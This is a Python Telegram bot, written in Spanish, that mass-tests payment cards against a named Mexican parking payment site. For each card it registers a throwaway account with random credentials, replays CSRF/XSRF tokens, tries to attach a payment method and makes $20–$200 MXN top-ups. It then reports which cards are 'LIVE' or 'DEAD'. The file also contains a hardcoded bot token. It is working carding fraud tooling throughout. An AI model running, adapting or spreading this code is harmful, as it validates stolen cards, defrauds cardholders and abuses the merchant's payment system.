import logging
import os
import random
import re
import string
import time
from concurrent.futures import ThreadPoolExecutor, as_completed
from urllib.parse import unquote

import requests
import telebot
from bs4 import BeautifulSoup

# --- CONFIGURACIÓN FINAL PARK INDE ---
BOT_TOKEN = os.getenv(
    "BOT_TOKEN", "8683769348:AAHfqc_ZRJj_tfALTGt3uMBDoiZeuoYK-OY"
).strip()
DOMAIN = "https://park.inde.com.mx"
INERTIA_VERSION = os.getenv(
    "INERTIA_VERSION", "10635f61390c60da2f5d7fbf3a987f84"
)
MAX_WORKERS = 5

logging.basicConfig(
    level=logging.INFO, format="%(asctime)s - %(levelname)s - %(message)s"
)
logger = logging.getLogger(__name__)

BIN_PREFIXES = {
    "557910": "BANCO SANTANDER MEXICO DEBIT 🇲🇽",
    "520416": "BANCO SANTANDER MEXICO 🇲🇽",
    "415231": "BBVA MEXICO DEBIT 🇲🇽",
    "491566": "BBVA MEXICO CREDIT 🇲🇽",
    "526794": "BANORTE MEXICO 🇲🇽",
    "476696": "BANORTE MEXICO 🇲🇽",
    "549113": "CITIBANAMEX MEXICO 🇲🇽",
    "402762": "CITIBANAMEX MEXICO 🇲🇽",
    "518534": "SCOTIABANK MEXICO 🇲🇽",
    "449854": "HSBC MEXICO 🇲🇽",
    "521052": "NU MEXICO CREDIT 🇲🇽",
    "530691": "NU MEXICO CREDIT 🇲🇽",
    "557907": "SPIN BY OXXO DEBIT 🇲🇽",
}


def detectar_banco_por_bin(tarjeta_raw):
    digitos = re.sub(r"\D", "", str(tarjeta_raw or ""))
    if len(digitos) < 6:
        return "BANCO NO IDENTIFICADO 🇲🇽"

    for longitud in (8, 6):
        prefijo = digitos[:longitud]
        if prefijo in BIN_PREFIXES:
            return BIN_PREFIXES[prefijo]

    if digitos.startswith("4"):
        return "VISA CARD 🇲🇽"
    if digitos[:2] in ("51", "52", "53", "54", "55") or (
        len(digitos) >= 4 and 2221 <= int(digitos[:4]) <= 2720
    ):
        return "MASTERCARD 🇲🇽"
    if digitos.startswith(("34", "37")):
        return "AMERICAN EXPRESS 🇲🇽"

    return "BANCO NO IDENTIFICADO 🇲🇽"


class ParkINDEMassBot:
    def __init__(self):
        self.pool = []
        self._init_pool()

    def _init_pool(self):
        for i in range(10):
            s = requests.Session()
            s.headers.update(
                {
                    "User-Agent": (
                        "Mozilla/5.0 (Android 14; Mobile; rv:164.0) "
                        "Gecko/164.0 Firefox/164.0"
                    )
                }
            )
            try:
                s.get(f"{DOMAIN}/register", timeout=15)
            except Exception:
                pass
            self.pool.append(
                {
                    "idx": i,
                    "sesion": s,
                    "lastuse": time.time(),
                }
            )

    def _next_acct(self):
        self.pool.sort(key=lambda k: k["lastuse"])
        if not self.pool:
            return None
        acc = self.pool.pop(0)
        acc["lastuse"] = time.time()
        return acc

    def _gen_random_data(self):
        chars = string.ascii_lowercase + string.digits
        sufijo = "".join(random.choice(chars) for _ in range(9))
        email = f"user_{sufijo}@gmail.com"
        name = f"Usuario {random.randint(1000, 9999)}"
        password = f"Pass#{random.randint(1000, 9999)}aB"
        return {
            "name": name,
            "email": email,
            "password": password,
            "password_confirmation": password,
            "terms": True,
        }

    def _get_xsrf_token(self, sesion):
        raw_cookie = sesion.cookies.get("XSRF-TOKEN", "")
        return unquote(raw_cookie) if raw_cookie else ""

    def _extract_csrf_fallback(self, html_bytes):
        soup = BeautifulSoup(
            html_bytes.decode("utf-8", errors="ignore"), "html.parser"
        )
        for name_attr in ("csrf-token", "_csrfToken", "csrf_token", "_token"):
            meta = soup.find("meta", {"name": name_attr})
            if meta and meta.get("content"):
                return meta["content"]
            inp = soup.find("input", {"name": name_attr})
            if inp and inp.get("value"):
                return inp["value"]
        return ""

    def _build_laravel_headers(
        self, sesion, referer=f"{DOMAIN}/balance", inertia=False, accept_json=False
    ):
        xsrf = self._get_xsrf_token(sesion)
        headers = {
            "Accept": (
                "application/json, text/plain, */*"
                if accept_json
                else "text/html, application/xhtml+xml"
            ),
            "X-Requested-With": "XMLHttpRequest",
            "Referer": referer,
        }
        if xsrf:
            headers["X-XSRF-TOKEN"] = xsrf
        if inertia:
            headers["X-Inertia"] = "true"
            headers["X-Inertia-Version"] = INERTIA_VERSION
        return headers

    def _limpiar_mensaje_respuesta(self, texto_raw):
        limpio = re.sub(r"\s+", " ", str(texto_raw or "")).strip()
        if not limpio:
            return "Sin respuesta del servidor."
        if (
            "Auth\\/Login" in limpio
            or '"component":"Auth/Login"' in limpio
            or "component:Auth\\/Login" in limpio
        ):
            return "Sesión no autenticada (redirigido a Auth/Login)."
        if "payment_method_id" in limpio and "obligatorio" in limpio:
            return (
                "Falta método de pago asociado (payment_method_id obligatorio "
                "en cuenta nueva sin Stripe PM)."
            )
        match_msg = re.search(r'"?message"?\s*:\s*"([^"]+)"', limpio)
        if match_msg:
            return match_msg.group(1).strip()
        return limpio[:150]

    def _registrar_cuenta_gen(self, sesion):
        resp_reg_page = sesion.get(f"{DOMAIN}/register", timeout=15)
        csrf_form = self._extract_csrf_fallback(resp_reg_page.content)
        xsrf_reg = self._get_xsrf_token(sesion)

        reg_headers = self._build_laravel_headers(
            sesion, referer=f"{DOMAIN}/register", inertia=True, accept_json=False
        )
        reg_headers["Content-Type"] = "application/json"
        if xsrf_reg and "X-XSRF-TOKEN" not in reg_headers:
            reg_headers["X-XSRF-TOKEN"] = xsrf_reg

        datos_gen = self._gen_random_data()
        payload_reg = {
            "name": datos_gen["name"],
            "email": datos_gen["email"],
            "password": datos_gen["password"],
            "password_confirmation": datos_gen["password_confirmation"],
            "terms": datos_gen["terms"],
        }
        if csrf_form:
            payload_reg["_token"] = csrf_form

        r_reg = sesion.post(
            f"{DOMAIN}/register",
            json=payload_reg,
            headers=reg_headers,
            timeout=15,
            allow_redirects=True,
        )
        logger.info(
            "POST /register (%s) -> status=%s url=%s body=%s",
            datos_gen["email"],
            r_reg.status_code,
            r_reg.url,
            r_reg.text[:140].replace("\n", " "),
        )
        if (
            r_reg.status_code >= 400
            or "Auth\\/Register" in r_reg.text
            or '"component":"Auth/Register"' in r_reg.text
        ):
            return False, self._limpiar_mensaje_respuesta(r_reg.text)
        return True, ""

    def _obtener_pm_y_wallet(self, sesion, referer=f"{DOMAIN}/balance"):
        payment_method_id = None
        wallet_id = None

        r_pm = sesion.get(
            f"{DOMAIN}/payment-methods",
            headers=self._build_laravel_headers(
                sesion, referer=referer, accept_json=True
            ),
            timeout=15,
        )
        logger.info(
            "GET /payment-methods -> status=%s body=%s",
            r_pm.status_code,
            r_pm.text[:140].replace("\n", " "),
        )
        if r_pm.status_code == 200:
            try:
                pm_json = r_pm.json()
                pm_list = (
                    pm_json.get("data", []) if isinstance(pm_json, dict) else []
                )
                if pm_list:
                    payment_method_id = pm_list[0].get("id")
            except Exception:
                pass

        r_wallet = sesion.get(
            f"{DOMAIN}/api/wallet",
            headers=self._build_laravel_headers(
                sesion, referer=referer, accept_json=True
            ),
            timeout=15,
        )
        logger.info(
            "GET /api/wallet -> status=%s body=%s",
            r_wallet.status_code,
            r_wallet.text[:140].replace("\n", " "),
        )
        if r_wallet.status_code == 200:
            try:
                w_json = r_wallet.json()
                if isinstance(w_json, dict):
                    wallet_id = w_json.get("id") or (
                        w_json.get("data", {}).get("id")
                        if isinstance(w_json.get("data"), dict)
                        else None
                    )
            except Exception:
                pass

        return payment_method_id, wallet_id

    def _asociar_tarjeta(self, sesion):
        sesion.get(f"{DOMAIN}/payment-method/create", timeout=15)
        payment_method_id, wallet_id = self._obtener_pm_y_wallet(
            sesion, referer=f"{DOMAIN}/payment-method/create"
        )
        if not payment_method_id:
            return (
                False,
                None,
                wallet_id,
                "Falta método de pago asociado (payment_method_id obligatorio "
                "en cuenta nueva sin Stripe PM).",
            )

        headers_pm = self._build_laravel_headers(
            sesion,
            referer=f"{DOMAIN}/payment-method/create",
            inertia=True,
            accept_json=False,
        )
        headers_pm["Content-Type"] = "application/json"
        payload_pm = {
            "payment_method_id": payment_method_id,
            "default_payment_method": False,
        }
        r_assoc = sesion.post(
            f"{DOMAIN}/payment-method",
            json=payload_pm,
            headers=headers_pm,
            timeout=15,
        )
        logger.info(
            "POST /payment-method -> status=%s body=%s",
            r_assoc.status_code,
            r_assoc.text[:160].replace("\n", " "),
        )
        if r_assoc.status_code >= 400:
            return (
                False,
                payment_method_id,
                wallet_id,
                self._limpiar_mensaje_respuesta(r_assoc.text),
            )
        return True, payment_method_id, wallet_id, f"Asociada ({payment_method_id})."

    def charge_card_via_web_flow(
        self, carta, mes, ano, cvv, importe=50, modo="charge"
    ):
        acct = self._next_acct()
        banco = detectar_banco_por_bin(carta)
        ult4 = carta[-4:] if len(carta) >= 4 else "?"
        monto_objetivo = int(importe) if importe else 50

        if not acct:
            return {
                "estado_oper": "failed",
                "tipo_resultado": "DECLINED",
                "mensaje_servicio": "Pool agotado",
                "tiempo_real_duran": "00.00",
                "tarjetacuatro": ult4,
                "monto": monto_objetivo,
                "banco": banco,
            }

        sesion = acct["sesion"]
        ini_tiempo = time.time()
        status = "failed"
        tipo_resultado = "DECLINED"
        rep_msg = ""

        try:
            # 1. Crear cuenta nueva ("gen")
            registrado, err_reg = self._registrar_cuenta_gen(sesion)
            if not registrado:
                status = "failed"
                tipo_resultado = "DECLINED"
                rep_msg = (
                    f"Falló registro gen: {err_reg}"
                    if err_reg
                    else "Falló el registro automático de cuenta."
                )
            else:
                # 2. Intentar asociar tarjeta primero (aplica tanto en AUTH como en CHARGED)
                asociada, payment_method_id, wallet_id, msg_asoc = (
                    self._asociar_tarjeta(sesion)
                )

                if not asociada:
                    # Si no asocia -> rechazada (misma respuesta que al intentar asociar)
                    status = "failed"
                    tipo_resultado = "DECLINED"
                    rep_msg = msg_asoc
                elif modo == "auth":
                    # Si asocia y es AUTH (no hace recarga) -> LIVE AUTH / FONDOS
                    status = "auth_live"
                    tipo_resultado = "LIVE AUTH"
                    rep_msg = f"LIVE AUTH / FONDOS · {msg_asoc}"
                else:
                    # 3. Si asocia en CHARGED -> intentar recarga por monto_objetivo
                    resp_balance_page = sesion.get(f"{DOMAIN}/balance", timeout=15)
                    xsrf_token = self._get_xsrf_token(
                        sesion
                    ) or self._extract_csrf_fallback(resp_balance_page.content)

                    if not wallet_id:
                        _, wallet_id = self._obtener_pm_y_wallet(
                            sesion, referer=f"{DOMAIN}/balance"
                        )

                    payload_cargo = {
                        "amount": monto_objetivo,
                        "payment_method_id": payment_method_id,
                    }
                    if wallet_id is not None:
                        payload_cargo["wallet_id"] = wallet_id

                    headers_cargo = self._build_laravel_headers(
                        sesion, referer=f"{DOMAIN}/balance", inertia=True
                    )
                    headers_cargo["Content-Type"] = "application/json"
                    if xsrf_token and "X-XSRF-TOKEN" not in headers_cargo:
                        headers_cargo["X-XSRF-TOKEN"] = xsrf_token

                    r_resul = sesion.post(
                        f"{DOMAIN}/balance",
                        json=payload_cargo,
                        headers=headers_cargo,
                        timeout=15,
                    )
                    logger.info(
                        "POST /balance -> status=%s body=%s",
                        r_resul.status_code,
                        r_resul.text[:160].replace("\n", " "),
                    )

                    texto_limpio = self._limpiar_mensaje_respuesta(r_resul.text)

                    if r_resul.status_code == 200 and (
                        "exitoso" in r_resul.text.lower()
                        or "confirma" in r_resul.text.lower()
                        or "success" in r_resul.text.lower()
                    ):
                        # Asoció y recargó -> LIVE CHARGED
                        status = "charged_live"
                        tipo_resultado = "LIVE CHARGED"
                        rep_msg = "LIVE CHARGED · Pago confirmado por sistema."
                    else:
                        # Asoció pero NO completó la recarga -> LIVE AUTH / FONDOS
                        status = "auth_live"
                        tipo_resultado = "LIVE AUTH"
                        detalle_recarga = (
                            texto_limpio
                            if texto_limpio
                            else "Recarga no completada"
                        )
                        rep_msg = (
                            f"LIVE AUTH / FONDOS (sin recarga: {detalle_recarga})"
                        )

        except Exception as exep:
            status = "failed"
            tipo_resultado = "DECLINED"
            base_msg = rep_msg if rep_msg else str(exep)
            rep_msg = f"{base_msg}, falló el escaneo."

        duracion_segundos = f"{time.time() - ini_tiempo:05.2f}"

        return {
            "estado_oper": status,
            "tipo_resultado": tipo_resultado,
            "mensaje_servicio": rep_msg,
            "tiempo_real_duran": duracion_segundos,
            "tarjetacuatro": ult4,
            "monto": monto_objetivo,
            "banco": banco,
        }

    def proc_arch(self, txt_cuerpo_raw, amount, modo="charge"):
        ls_respuestas = []
        lista_cartas = txt_cuerpo_raw.strip().splitlines()
        fvs_mapa = {}

        with ThreadPoolExecutor(max_workers=MAX_WORKERS) as exec_pool:
            for linea in [f.strip() for f in lista_cartas if f.strip()]:
                fParts = linea.split("|") if "|" in linea else linea.split(",")
                if len(fParts) < 4:
                    continue

                fc_num, fme, larye, cvc = [p.strip() for p in fParts[:4]]
                lCobrado = exec_pool.submit(
                    self.charge_card_via_web_flow,
                    fc_num,
                    fme,
                    larye,
                    cvc,
                    amount,
                    modo,
                )
                fvs_mapa[lCobrado] = linea

            for trabajo_completado in as_completed(fvs_mapa.keys()):
                filaInfo = fvs_mapa.get(trabajo_completado)
                resultado_objeto = trabajo_completado.result()
                registro_finalizado = dict(resultado_objeto, origLine=filaInfo)
                ls_respuestas.append(registro_finalizado)

        return ls_respuestas


######################################################################
################## LÓGICA EXTERNA PARA TELEGRAM ####################

user_selected_action = {}


def construir_salida_grafica(detalles_generales, etiqueta_origen):
    estado = detalles_generales.get("estado_oper")
    if estado == "charged_live":
        emoji = "🟢"
        status_text = "LIVE CHARGED"
        estado_label = "LIVE CHARGED"
    elif estado == "auth_live":
        emoji = "🟡"
        status_text = "LIVE AUTH / FONDOS"
        estado_label = "LIVE AUTH / FONDOS"
    else:
        emoji = "🔴"
        status_text = "CHARGED FAILED"
        estado_label = "DECLINED"

    mensaje_op = detalles_generales.get("mensaje_servicio", "").replace('"', "")
    tiempo = detalles_generales.get("tiempo_real_duran", "00.00")
    monto = detalles_generales.get("monto", 50)
    banco = detalles_generales.get("banco") or detectar_banco_por_bin(
        etiqueta_origen
    )

    return f"""{emoji} TRANSACCIÓN · {status_text}
━━━━━━━━━━━━━━━━━━━━━━

💳 Tarjeta: {etiqueta_origen}
💰 Importe: ${monto} MXN
🏦 Banco: {banco}
🌐 Gateway: INDE
⏰ Tiempo: {tiempo} s
📡 Estado: {estado_label}
📇 Respuesta: {mensaje_op}

━━━━━━━━━━━━━━━━━━━━━━
   🗯 G.T.A THE FATHERBOT 🗯"""


def registrar_handlers(app_telebot):
    @app_telebot.message_handler(commands=["start"])
    def saludarInicio(message):
        markup = telebot.types.ReplyKeyboardMarkup(
            resize_keyboard=True, row_width=2
        )
        btn_auth = telebot.types.KeyboardButton("🔑 AUTH (Asociar)")
        btn_20 = telebot.types.KeyboardButton("💰 $20 MXN")
        btn_50 = telebot.types.KeyboardButton("💰 $50 MXN")
        btn_100 = telebot.types.KeyboardButton("💰 $100 MXN")
        btn_200 = telebot.types.KeyboardButton("💰 $200 MXN")
        markup.add(btn_auth, btn_20, btn_50, btn_100, btn_200)
        app_telebot.reply_to(
            message, "Selecciona una opción:", reply_markup=markup
        )

    @app_telebot.message_handler(
        func=lambda msg: msg.text
        and msg.text
        in [
            "🔑 AUTH (Asociar)",
            "💰 $20 MXN",
            "💰 $50 MXN",
            "💰 $100 MXN",
            "💰 $200 MXN",
        ]
    )
    def handle_buttons(message):
        action_map = {
            "🔑 AUTH (Asociar)": ("auth", 50),
            "💰 $20 MXN": ("charge", 20),
            "💰 $50 MXN": ("charge", 50),
            "💰 $100 MXN": ("charge", 100),
            "💰 $200 MXN": ("charge", 200),
        }
        modo, selected_amount = action_map.get(message.text, ("charge", 50))
        user_selected_action[message.chat.id] = (modo, selected_amount)

        instruccion = (
            f"asociar (AUTH · ref ${selected_amount} MXN)"
            if modo == "auth"
            else f"cargar ${selected_amount} MXN"
        )
        app_telebot.send_message(
            message.chat.id,
            f"Mándame el archivo .txt o el texto con las tarjetas para {instruccion}.",
        )

    def ejecutar_procesamiento(message, content, modo, amount):
        etiqueta_proc = (
            f"AUTH (ref ${amount} MXN)" if modo == "auth" else f"${amount} MXN"
        )
        app_telebot.send_message(
            message.chat.id,
            f"Procesando {len(content.splitlines())} tarjetas ({etiqueta_proc})... ⏳",
        )

        gestor_instancias_parking = ParkINDEMassBot()
        resultados = gestor_instancias_parking.proc_arch(
            content, amount, modo=modo
        )

        live_charged = sum(
            1 for r in resultados if r["estado_oper"] == "charged_live"
        )
        live_auth = sum(
            1 for r in resultados if r["estado_oper"] == "auth_live"
        )
        live_total = live_charged + live_auth
        dead_total = len(resultados) - live_total

        for res in resultados:
            output_text = construir_salida_grafica(res, res.get("origLine", ""))
            app_telebot.send_message(message.chat.id, output_text)

        app_telebot.send_message(
            message.chat.id,
            f"""📊 REPORTE FINAL · INDE · {etiqueta_proc}
🟢 Charged: {live_charged} | 🟡 Auth/Fondos: {live_auth} | ❌ Dead: {dead_total} 👤 User: CERVANDO PRIORIDAD 1 C.D.P.S (CDPS009) 🗯 G.T.A THE FATHERBOT 🗯""",
        )

    @app_telebot.message_handler(func=lambda msg: msg.document is not None)
    def handle_doc(message):
        file_info = app_telebot.get_file(message.document.file_id)
        downloaded_file = app_telebot.download_file(file_info.file_path)
        content = downloaded_file.decode("utf-8", errors="ignore")

        modo, amount = user_selected_action.pop(
            message.chat.id, ("charge", 50)
        )
        ejecutar_procesamiento(message, content, modo, amount)

    @app_telebot.message_handler(func=lambda msg: bool(msg.text))
    def handle_text_cards(message):
        if message.chat.id not in user_selected_action:
            return

        modo, amount = user_selected_action.pop(message.chat.id)
        ejecutar_procesamiento(message, message.text, modo, amount)


if __name__ == "__main__":
    if not BOT_TOKEN:
        raise RuntimeError("Falta BOT_TOKEN.")
    logger.info("Iniciando bot de Telegram...")
    app_telebot = telebot.TeleBot(BOT_TOKEN)
    registrar_handlers(app_telebot)
    app_telebot.remove_webhook()
    app_telebot.polling(none_stop=True, interval=0, timeout=20)
